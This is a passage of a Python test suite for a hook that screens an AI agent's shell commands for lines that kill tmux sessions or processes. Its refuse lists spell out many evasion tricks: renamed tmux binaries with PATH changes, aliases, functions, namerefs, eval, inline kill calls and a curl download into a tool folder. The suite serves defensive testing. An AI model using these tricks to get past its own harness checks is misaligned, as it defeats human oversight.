                 "while [ -z \"$(grep \"^cron=\" /tmp/zq/a.log 2>/dev/null)\" ] || ! grep -q \"cron=\" /tmp/zq/b.log 2>/dev/null || [ $(stat -c %Y /tmp/zq/b.log) -lt $(date -d \"-1 min\" +%s) ]; do sleep 20; done",
                 "n=0; while [ $n -lt 3 ]; do if [ \"$(cut -d. -f1 /proc/loadavg)\" -lt 42 ]; then n=$((n+1)); else n=0; fi; sleep 5; done",
                 "while kill -0 4083811 2>/dev/null; do sleep 5; done; while pgrep -f \"[c]argo test -p a --bin b\" >/dev/null && [ $(date +%s) -lt $(( $(date +%s) + 1 )) ]; do sleep 5; done")
        with open(os.path.join(self.repo, "loop.sh"), "w", encoding="utf-8") as f:
            f.write("#!/bin/sh\n" + "\n".join(loops) + "\n")
        self.table(refuse=(), allow=[f"timeout 280 sh -c '{x}'; ssh h 'tmux ls'; echo waited=$?" for x in loops if "stat -L" not in x] + [f"cd {self.repo} && sh loop.sh; ssh h 'tmux ls'"])
        for text in loops:
            self.assertTrue(g._WAITS.fullmatch(text), text)
        for text in ("[ $(true) ./t kill-server ]", "[ $(date) ]", "[ $(date +%s) -lt 5 ] ./t", "echo $(date)", "[ -f /tmp/t kill-server ]", "[ $(date +%s) -lt kill ]", "sleep $(date +%s)", "[ $(date \"+%s; ./t\") -lt 5 ]",
                     "n=./t", "N=/tmp/t", "PS4=5", "f=1 ./t", "date +%s kill-server", "cat /tmp/a /tmp/b", "grep \"a b\" /tmp/x", "grep -f /tmp/t /tmp/x", "date -d \"tmux kill-server\"", "date > /tmp/f", "date 2>&1", "date | ./run", "date & true",
                     "[ $(date +%s) -lt 5 ] # ./t", "set -x", "eval true", "f() { date; }", "`date`", "true <<E", "while true; do ./t; done", "$n", "$(date)", "\"$(date)\"", "stat -c %n /tmp/x", "for n in ./t; do sleep 1; done", "[ $_ = 5 ]", "kill 5", "kill -0 5 6", "pgrep -f \"a b\"", "[ $(date +%s) -lt 5 ]; pgrep -f \"t kill-server\" >/dev/null", "[ $(date +%s) -lt 5 ]; kill -0 5", "pgrep -f \"a; ./t\" >/dev/null", "sleep 5\\", "test $(date) -lt 5 6"):
            self.assertFalse(g._WAITS.fullmatch(text), text)

    def test_a_printf_whose_first_word_starts_as_text_sets_no_name(self):
        made = "cp $(command -v tmux) t"
        self.table(refuse=[f"{made}; {c}" for c in ("printf $X $(true) ./t kill-server", "printf \"$X\" x $(true) ./t kill-server", "printf -{v,x} n $(true) ./t kill-server", "printf \"-v\" n $(true) ./t kill-server")],
                   allow=[f"{c}; {x}" for c in (made, "ssh h 'tmux ls'") for x in (
                       "printf 'n=%s $\\n' $(ls) a b", "printf \"n $n %s\\n\" $(ls) a b", "printf \"%s $n\\n\" $(ls) a b", "printf \"Done $n %s\\n\" \"$(date) built it now\"")])


class RepairPass(HostCase):
    """B-21 guard repair (review findings on fmguard.py). Each case fails on the code before its fix."""

    def test_a_bash_builtin_beside_a_path_maker_is_read_as_the_builtin_unless_something_can_replace_it(self):
        # cd, export and exit run no command word, and a builtin wins over PATH: `cd /tmp && python3 x.py` is no tmux line.
        # Still refused: enable -n (also spelt with quotes, or built from a variable), a function or alias, a computed name
        self.table(refuse=(
            "enable -n cd; cp $(command -v tmux) /tmp/b/cd; PATH=/tmp/b:$PATH; cd kill-server",
            "en\"\"able -n cd; cp $(command -v tmux) /tmp/b/cd; PATH=/tmp/b:$PATH; cd kill-server",
            "x=enable; $x -n cd; cp $(command -v tmux) /tmp/b/cd; PATH=/tmp/b:$PATH; cd kill-server",
            "cd() { kill-server; }; cp $(command -v tmux) /tmp/b/t; cd kill-server",
        ), allow=(
            "cd /tmp && python3 x.py",
            "export FOO=1; python3 x.py",
            "python3 a.py; exit $?",
            "cd /tmp && tar xf -",
        ))

    def test_an_import_check_beside_a_later_command_does_not_break_the_line(self):
        # the import check reused the names `made` and `base` of check_bash's own loop: the next cd raised TypeError and
        # the hook refused the call as an internal error
        self.table(refuse=(), allow=("python3 -c 'import os' && cd /tmp && ls", "cd /tmp && python3 -c \"import json\"; ls"))

    def test_a_host_kill_line_does_not_overwrite_the_prefix_dict_a_later_trap_reads(self):
        # `pre` was replaced by a list, and trap then merged it as a dict: TypeError, a refusal as an internal error
        for cmd in ("$BIN build; trap 'rm -f /tmp/x' EXIT", "python3 gen.py; ./newtool; trap 'echo done' EXIT"):
            with self.subTest(cmd=cmd):
                g.check_bash(cmd, self.ctx())  # raises, before the fix

    def test_a_pkill_that_links_to_pgrep_does_not_make_pgrep_a_pkill(self):
        # procps installs pkill as a link to pgrep: the digest of that binary was filed as pkill, so `pgrep claude` was refused
        real = shutil.which("pgrep")
        if not real:
            self.skipTest("no pgrep here")
        folder = tempfile.mkdtemp(prefix="zq-procps-", dir=PRIV)
        shutil.copy(real, os.path.join(folder, "pgrep"))
        os.symlink("pgrep", os.path.join(folder, "pkill"))
        mock.patch.dict(os.environ, {"PATH": folder + os.pathsep + os.environ.get("PATH", "")}).start()
        self.addCleanup(mock.patch.stopall)
        for name in ("_host_heads", "_host_bins", "_copy_name"):  # the caches the fix adds or keeps, per process
            cache = getattr(g, name, None)
            if cache is not None:
                cache.cache_clear()
                self.addCleanup(cache.cache_clear)
        self.table(refuse=("pkill claude",), allow=("pgrep claude",))

    def test_an_inline_kill_in_another_spelling_is_refused(self):
        # perl's fat comma, an import alias of os, `from os import *`, and ruby's Process.kill (no check read these)
        self.table(refuse=(
            "perl -e 'kill 9 => 695143'",
            "python3 -c \"import os as o; o.kill(695143, 9)\"",
            "python3 -c \"from os import *; kill(695143, 9)\"",
            "ruby -e 'Process.kill(9, 695143)'",
        ), allow=(
            "perl -e 'kill 0 => 695143'",
            "python3 -c \"import os as o; o.kill(999999, 0)\"",
        ))

    def test_a_refused_git_dir_does_not_advise_a_literal_path_that_is_refused_too(self):
        r = self.guard("GIT_WORK_TREE=$X git checkout -- x.py")  # T-6665: any value, a literal absolute one included, is unknown
        self.assertIsNotNone(r)
        self.assertNotIn("literal absolute", str(r.detail))
        self.assertIn("pass -C DIR", str(r.detail))

    def test_the_check_count_of_an_earlier_bash_call_does_not_carry_into_this_one(self):
        saved = g._CHECK_CALLS[0]
        self.addCleanup(g._CHECK_CALLS.__setitem__, 0, saved)
        g._CHECK_CALLS[0] = g._CHECK_CALL_CAP + 1  # a process that has judged many commands: the count is past the cap
        # two readings (the $( prints a literal): each reading is checked with a deadline, so none resets the count itself
        r = self.guard("echo $(echo ls); echo $(echo pwd)")
        self.assertNotIn("too many checks", str(r.detail) if r else "")


class OrdinaryBesideAMaker(HostCase):
    """T-6925: a line that ends no session and passes on live was refused beside python3, ssh or a script when anything on it
    spelt PATH, function or enable, defined a function or uploaded a file: 14 of 1,200 commands that ran."""
    def test_words_functions_and_uploads_that_change_no_program_are_no_kill_line(self):
        self.table(allow=(
            "cd /tmp && T=/x && PYTHONPATH=$T python3 -m unittest a",
            "cd /tmp && PATH=/x:$PATH timeout 9 python3 -m unittest a",
            "sampo workers enable node1; cd /tmp; timeout 9 python3 x.py",
            "grep -n 'function f()' x.js; echo \"$PATH\"; cd y; python3 z.py; mv a b",
            "git commit -m 'enable the function'; cd y && python3 z.py; mv a b",
            "S=/tmp/x; python3 mk.py; scp -q $S/a u@h:/home/u/.cache/a && timeout 9 ssh u@h 'chmod +x ~/.cache/a; ~/.cache/a'",
            "python3 - <<'E'\nprint(f())\nE\nscp -q a u@h:/tmp/",
            "cd w && splice(){ s=$(grep -n \"$1\" w.py | head -1); head -n 3 w.py > w.new; mv w.new w.py; }; splice a b",
            "cl(){ grep -c \"$1\" x; }; python3 mk.py; echo $(cl a)",
            "export X='the function'; cd y; python3 z.py",
            # the review of this rule: a bare X=… or an export X=… with no option may hold the word, and read, printf and for that
            # name their variable in full, beside values they only print or go through, take nothing back
            "X='enable the function'; cd y; python3 z.py",
            "n=3; X='the function'; cd y; read -r a b < f; printf '%s\\n' \"$n\"; for i in $X; do echo $i; done; python3 z.py",
        ), refuse=(
            "python3 mk.py; zq kill-server",
            "python3 mk.py; false && zq(){ :; }; zq kill-server",
            "python3 mk.py; if false; then zq(){ :; }; fi; zq kill-server",
            "zq(){ :; }; unset -f zq; python3 mk.py; zq kill-server",
            "(zq(){ :; }); python3 mk.py; zq kill-server",
            "zq(){ :; }; python3 mk.py; bash -c 'zq kill-server'",
            "zq(){ :; }; python3 mk.py; env zq kill-server",
            "zq(){ :; }; python3 mk.py; command zq kill-server",
            "cp $(command -v tmux) /tmp/b/zq; PATH=/tmp/b:$PATH; zq kill-server; zq(){ :; }",
            "scp $(command -v tmux) localhost:/tmp/b/zq; /tmp/b/zq kill-server",
            "mv(){ tmux \"$@\"; }; cp a b; mv kill-server",
            "eval 'mv(){ tmux \"$@\"; }'; cp a b; mv kill-server",
            "function mv { tmux \"$@\"; }; cp a b; mv kill-server",
            "cp $(command -v tmux) /tmp/b/mv; export PATH=/tmp/b:$PATH; mv kill-server",
            "cp $(command -v tmux) /tmp/b/mv; : ${PATH:=/tmp/b}; mv kill-server",
            "cp $(command -v tmux) /tmp/b/mv; read PATH <<< /tmp/b; mv kill-server",
            "cp $(command -v tmux) /tmp/b/mv; printf -v PATH %s /tmp/b; mv kill-server",
            "cp $(command -v tmux) /tmp/b/mv; setp(){ export \"$1\"; }; setp PATH=/tmp/b; mv kill-server",
            "a=alias; $a mv=tmux; shopt -s expand_aliases; cp a b; mv kill-server",
            "cp $(command -v tmux) /tmp/b/mv; for PATH in /tmp/b; do mv kill-server; done",
            "builtin enable -n cd; cp $(command -v tmux) /tmp/b/cd; PATH=/tmp/b:$PATH; cd kill-server",
            "b=built; ${b}in enable -n cd; cp $(command -v tmux) /tmp/b/cd; PATH=/tmp/b:$PATH; cd kill-server",
        ))

    def test_words_for_another_shell_a_message_a_body_and_a_tool_folder_rename_nothing(self):
        """The five false refusals another reader traced on staging, and what they look like."""
        with mock.patch.object(g.os.path, "lexists", lambda p, real=os.path.lexists: False if ".cargo" in p else real(p)):
            self.table(allow=(
                "scp app.service h:/etc/systemd/system/ && ssh h 'systemctl enable --now app'",
                "scp x h: && ssh h 'export PATH=/opt/bin:$PATH; y'",
                "export PATH=\"$HOME/.cargo/bin:$PATH\" && cargo build && cp target/release/x bin/",
                "PATH=/usr/local/bin:$PATH && cp a b",
                "cp a b && git commit -m \"hash the key\"",
                "cat > app.js <<'E'\nfunction main() {\n}\nE\ncp app.js dist/",
            ), refuse=(
                "alias cp=tmux; cp kill-server", "cp() { tmux \"$@\"; }; cp kill-server", "eval 'alias cp=tmux'; cp kill-server",
                "cp $(command -v tmux) ~/.cargo/bin/mv; export PATH=\"$HOME/.cargo/bin:$PATH\"; mv kill-server",
                "cp $(command -v tmux) /tmp/b/mv; export PATH=/tmp/b:$PATH; mv kill-server",
                # the third review: a backup takes another name, and in '…' $HOME is a folder of that name here
                *(f"{put}; export PATH=~/.local/bin:$PATH; mv kill-server" for put in (
                    "cp -b -S v x/m ~/.local/bin/m", "cp -bS v x/m ~/.local/bin/m", "install --suffix=v x/m ~/.local/bin/m", "ln --backup -S v x/m ~/.local/bin/m", "mv --suf v x/m ~/.local/bin/m")),
                "export PATH='$HOME/.cargo/bin:$PATH'; mv kill-server", "export 'PATH=~/.cargo/bin:$PATH'; mv kill-server",
                "HOME=/tmp/b; cp $(command -v tmux) /tmp/b/.cargo/bin/mv; export PATH=$HOME/.cargo/bin:$PATH; mv kill-server",
            ))
            for cmd in (
                # the review: the line itself may fill the folder, or HOME may be another
                *(f"{put}; export PATH=$HOME/.cargo/bin:$PATH; mv kill-server" for put in (
                    "cargo install x", "cargo build --out-dir ~/.cargo/bin", "cargo build --target-dir /tmp/b", "pip install x", "npm i -g x", "go install x@latest", "curl -so ~/.cargo/bin/mv https://x",
                    "tar -xf x.tar -C ~/.cargo/bin", "unzip x.zip -d ~/.cargo/bin", "make install", "git clone h:x ~/.cargo/bin", "./setup.sh", "python3 mk.py", "bash x.sh",
                    "cp -r b ~/.cargo/bin", "rsync -a b/ ~/.cargo/bin/", "cat t > ~/.cargo/bin/mv", "install -m755 t ~/.cargo/bin/mv")),
                *(f"{put}; cp a b; export PATH=$HOME/.cargo/bin:$PATH; mv kill-server" for put in (
                    "for HOME in /tmp/b; do :; done", "read HOME < f", "printf -v HOME /tmp/b", "declare HOME=/tmp/b", "typeset HOME=/tmp/b", "export HOME=/tmp/b", "declare -n h=HOME; h=/tmp/b",
                    "HOME+=/x", ": ${HOME:=/tmp/b}", "unset HOME", "getopts x HOME", "mapfile HOME < f")),
            ):
                with self.subTest(cmd=cmd):  # another check may name such a write first
                    self.assertIn("system", [k for k, _ in g.findings("Bash", {"command": cmd}, self.ctx())])
        with mock.patch.object(g.os.path, "lexists", lambda p, real=os.path.lexists: ".cargo/bin/mv" in p or real(p)):
            self.assertIn("system", [k for k, _ in g.findings("Bash", {"command": "cp a b; export PATH=$HOME/.cargo/bin:$PATH; mv kill-server"}, self.ctx())])

    def test_a_long_word_is_read_in_proportion_to_its_length(self):  # the review: 100 KB of letters took 93 s
        for word in ("a" * 100000, "a-" * 50000, "a.b" * 33000, "(" * 100000, "a ( " * 25000):
            with self.subTest(word=word[:4]):
                began = time.process_time()
                for line in ("cp a b; echo " + word, "cp a b; echo '" + word + "()'"):
                    g._renames_tools(g._line_cmds(line), line)
                self.assertLess(time.process_time() - began, 3)

    def test_a_function_that_hands_its_words_on_or_is_not_what_runs_is_a_kill_line(self):
        """The review again: the function's own words reach tmux, or the name runs a file or another definition."""
        for cmd in ("zq(){ xargs tmux <<< \"$1\"; }; python3 mk.py; zq kill-server", "zq(){ echo \"$1\" | xargs tmux; }; python3 mk.py; zq kill-server",
                    "python3 mk.py; zq(){ \"$@\"; }; set -- x; zq kill-server", "zq(){ echo x; } | cat; python3 mk.py; zq kill-server",
                    "zq(){ echo x; } & python3 mk.py; zq kill-server", "zq(){ echo x; }; python3 mk.py; ./zq kill-server",
                    "zq(){ python3 r.py \"$1\"; }; python3 mk.py; zq kill-server", "python3 mk.py; x='mv(){ echo x; }'; mv kill-server",
                    "python3 mk.py; cat <<E\nmv(){ echo x; }\nE\nmv kill-server", "python3 mk.py; bash -c 'mv(){ echo x; }'; mv kill-server"):
            with self.subTest(cmd=cmd):
                self.assertIn("system", [k for k, _ in g.findings("Bash", {"command": cmd}, self.ctx())])

    def test_a_name_set_through_a_nameref_or_a_variable_is_still_a_kill_line(self):
        """The review of T-6925's exceptions. Another check may name such a line first, so every finding is read."""
        for cmd in (
            # the review: a nameref sets the name it points to
            "cp $(command -v tmux) /tmp/b/mv; declare -n x=PATH; x=/tmp/b; mv kill-server",
            "cp $(command -v tmux) /tmp/b/mv; typeset -n x=PATH; x=/tmp/b; mv kill-server",
            "cp $(command -v tmux) /tmp/b/mv; declare -gn x=PATH; x=/tmp/b; mv kill-server",
            "cp $(command -v tmux) /tmp/b/mv; declare -xn x=PATH; x=/tmp/b; mv kill-server",
            "cp $(command -v tmux) /tmp/b/mv; declare -g -n x=PATH; x=/tmp/b; mv kill-server",
            "cp $(command -v tmux) /tmp/b/mv; setp(){ local -n x=$1; x=/tmp/b; }; setp PATH; mv kill-server",
            "cp $(command -v tmux) /tmp/b/mv; declare -n x; x=PATH; x=/tmp/b; mv kill-server",
            "cp $(command -v tmux) /tmp/b/mv; o=-n; declare $o x=PATH; x=/tmp/b; mv kill-server",
            "cp $(command -v tmux) /tmp/b/mv; n=PATH; declare -n x=$n; x=/tmp/b; mv kill-server",
            # the review: a builtin handed the name in a variable
            "cp $(command -v tmux) /tmp/b/mv; n=PATH; read \"$n\" <<< /tmp/b; mv kill-server",
            "cp $(command -v tmux) /tmp/b/mv; n=PATH; read -ra \"$n\" <<< /tmp/b; mv kill-server",
            "cp $(command -v tmux) /tmp/b/mv; n=PATH; printf -v \"$n\" /tmp/b; mv kill-server",
            "cp $(command -v tmux) /tmp/b/mv; n=PATH; printf \"-v$n\" /tmp/b; mv kill-server",
            "cp $(command -v tmux) /tmp/b/mv; n=PATH; mapfile \"$n\" <<< /tmp/b; mv kill-server",
            "cp $(command -v tmux) /tmp/b/mv; n=PATH; readarray -t \"$n\" <<< /tmp/b; mv kill-server",
            "cp $(command -v tmux) /tmp/b/mv; n=PATH; declare \"$n=/tmp/b\"; mv kill-server",
            "cp $(command -v tmux) /tmp/b/mv; n=PATH; export \"$n=/tmp/b\"; mv kill-server",
            "cp $(command -v tmux) /tmp/b/mv; n=PATH; readonly \"$n=/tmp/b\"; mv kill-server",
            "cp $(command -v tmux) /tmp/b/mv; n=PATH; typeset $n=/tmp/b; mv kill-server",
            "cp $(command -v tmux) /tmp/b/mv; n=PATH; unset \"$n\"; mv kill-server",
            "cp $(command -v tmux) /tmp/b/mv; n=PATH; let \"$n=1\"; mv kill-server",
            "cp $(command -v tmux) /tmp/b/mv; n=PATH; getopts x \"$n\" -x; mv kill-server",
            "cp $(command -v tmux) /tmp/b/mv; n=PATH; : ${!n:=/tmp/b}; mv kill-server",
            "cp $(command -v tmux) /tmp/b/mv; n=PATH; if read \"$n\" <<< /tmp/b; then :; fi; mv kill-server",
            "cp $(command -v tmux) /tmp/b/mv; n=PATH; command read \"$n\" <<< /tmp/b; mv kill-server",
            "cp $(command -v tmux) /tmp/b/mv; n=PATH; v=printf; $v -v \"$n\" /tmp/b; mv kill-server",
            "cp $(command -v tmux) /tmp/b/mv; n=PATH; eval \"$n=/tmp/b\"; mv kill-server",
            "cp $(command -v tmux) /tmp/b/mv; printf -vPATH /tmp/b; mv kill-server",
            "cp $(command -v tmux) /tmp/b/mv; printf -vPATH /tmp/b; export X='enable'; mv kill-server",
        ):
            with self.subTest(cmd=cmd):
                self.assertIn("system", [k for k, _ in g.findings("Bash", {"command": cmd}, self.ctx())])
